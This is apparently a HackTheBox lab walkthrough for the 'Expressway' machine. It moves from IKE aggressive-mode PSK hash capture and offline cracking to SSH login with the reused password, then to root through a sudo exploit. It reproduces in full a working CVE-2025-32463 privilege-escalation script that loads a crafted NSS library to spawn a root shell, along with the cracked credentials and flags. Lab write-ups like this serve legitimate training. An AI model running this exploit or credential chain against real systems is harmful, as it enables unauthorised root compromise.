# HTB: Expressway — Walkthrough

This document explains each step to pwn the machine, with brief rationale and the key outputs captured during the run.

---

## Target / Context

- **Target IP:** `10.10.11.87`
- **Observation from initial TCP scan:** Only `22/tcp` (SSH) open.

---

## 1) Discover IKE/ISAKMP over UDP

**Command**

```bash
sudo nmap -Pn -n -sU -p 500,4500,1701 --open --reason -sV --script ike-version \
  -oA scans/10.10.11.87-udp-ike 10.10.11.87
```

**Why**

- `500/udp` is IKE/ISAKMP; `4500/udp` is NAT-T; `1701/udp` is L2TP.
- We’re checking if an IPsec VPN endpoint is exposed (common on this box).

**Key Result**

```
500/udp  open          isakmp?   udp-response ttl 62
4500/udp open|filtered nat-t-ike no-response
```

→ Confirms IKE is reachable on UDP/500.

---

## 2) Probe IKE — Aggressive Mode (PSK-leak path)

**Command**

```bash
sudo ike-scan -A 10.10.11.87
```

**Why**

- If the gateway supports **Aggressive Mode** with **PSK**, it can return
  a hash that is **offline-crackable**.
- Also fingerprints transforms and reveals the **ID** used by the gateway.

**Key Result**

```
Aggressive Mode Handshake returned
  SA=(Enc=3DES Hash=SHA1 Group=2:modp1024 Auth=PSK ...)
  ID(Type=ID_USER_FQDN, Value=ike@expressway.htb)
  VID=... (XAUTH) ... (DPD)
  Hash(20 bytes)
```

→ We have `Auth=PSK`, **Aggressive Mode**, and an **ID**: `ike@expressway.htb`.

---

## 3) Capture the Aggressive-Mode PSK hash

**Command**

```bash
sudo ike-scan -A -P 10.10.11.87
```

**Why**

- `-P` prints the **PSK parameters** needed for cracking.
- The output includes a final **SHA1** you’ll crack with a dictionary.

**Key Snippet (truncated)**

```
... Hash(20 bytes)
...
8797115aac55dd2fa34f9d582dab951059a7d9ed
```

- The last value shown corresponds to the **PSK hash** we’ll attack.

> Note: The ID in the capture is `ID_USER_FQDN: ike@expressway.htb`, which also hints at a likely username to try later.

---

## 4) Crack the PSK offline

**Command**

```bash
sudo psk-crack psk.txt -d /mnt/c/Users/shado/Coding/CTF/tools/rockyou.txt
```

**Key Result**

```
key "freakingrockstarontheroad" matches SHA1 hash 8797115aac55dd2fa34f9d582dab951059a7d9ed
```

→ **Recovered PSK:** `freakingrockstarontheroad`

**Why this matters**

- On this machine, the **PSK value is re-used** as a user password, enabling a direct SSH foothold.

---

## 5) Hostname resolution (optional convenience)

If you want to use the vhost name in SSH (instead of the IP), add a hosts entry:

**Command**

```bash
echo "10.10.11.87 expressway.htb" | sudo tee -a /etc/hosts
```

**Why**

- The box uses `expressway.htb` in identifiers. Mapping the name helps with cleaner commands like `ssh ike@expressway.htb`.
- This **does not replace** the HTB VPN; it’s only local DNS resolution.

---

## 6) Foothold via SSH (credential reuse)

**Approach**

- **Username:** From the IKE ID: `ike@expressway.htb` ⇒ username `ike`.
- **Password:** Reuse the cracked **PSK** value.

**Command**

```bash
ssh ike@expressway.htb   # or: ssh ike@10.10.11.87
# Password: freakingrockstarontheroad
```

**Proof (from session)**

```text
ike@expressway:~$ ls
CVE-2025-32463_chwoot  Dockerfile  LinEnum.sh  pspy64  run.sh  sudo-chwoot.sh  user.txt

ike@expressway:~$ cat user.txt
8b5996c34d348bb1b5a584cd942cb552
```

---

## 7) Privilege Escalation — CVE-2025-32463 (sudo 1.9.17)

**Context**

```text
Sudo version 1.9.17
```

- Public PoC available: https://github.com/junxian428/CVE-2025-32463
- The exploit abuses `sudo` to load a crafted NSS library and **spawns a root shell**.

**Exploit Script (as used)**

```bash
cat > /tmp/priv_esc.sh <<'EOF'
#!/bin/bash
# sudo-chwoot.sh
# CVE-2025-32463 – Sudo EoP Exploit PoC by Rich Mirch
#                  @ Stratascale Cyber Research Unit (CRU)
STAGE=$(mktemp -d /tmp/sudowoot.stage.XXXXXX)
cd ${STAGE?} || exit 1

cat > woot1337.c<<'C'
#include <stdlib.h>
#include <unistd.h>
__attribute__((constructor)) void woot(void) {
  setreuid(0,0);
  setregid(0,0);
  chdir("/");
  execl("/bin/bash", "/bin/bash", NULL);
}
C

mkdir -p woot/etc libnss_
echo "passwd: /woot1337" > woot/etc/nsswitch.conf
cp /etc/group woot/etc
gcc -shared -fPIC -Wl,-init,woot -o libnss_/woot1337.so.2 woot1337.c

echo "woot!"
sudo -R woot woot
rm -rf ${STAGE?}
EOF

chmod +x /tmp/priv_esc.sh
/tmp/priv_esc.sh
```

**Result**

```text
woot!
root@expressway:/# whoami
root
root@expressway:/# cat /root/root.txt
eb0778819263c42e9b5dd1a9fedbfe1f
```

---

## TL;DR Flow

1. **UDP 500/4500 discovery** → IKE present.
2. **Aggressive Mode probe** (`ike-scan -A`) → PSK hash + ID `ike@expressway.htb`.
3. **Crack PSK** (`psk-crack`) → `freakingrockstarontheroad`.
4. **SSH as `ike`** using PSK as password → `user.txt`.
5. **Exploit sudo CVE-2025-32463** → root shell → `root.txt`.
